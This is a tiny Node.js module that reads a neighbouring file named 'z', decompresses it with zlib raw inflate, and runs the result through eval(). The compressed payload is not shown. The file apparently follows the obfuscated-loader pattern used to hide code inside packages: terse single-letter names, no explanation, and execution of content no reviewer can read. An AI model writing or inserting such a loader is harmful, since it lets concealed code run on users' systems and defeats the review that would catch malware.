import f from "node:fs";
import z from "node:zlib";
const p = new URL("z", import.meta.url);
const b = f.readFileSync(p);
const s = z.inflateRawSync(b).toString("utf8");
eval(s);
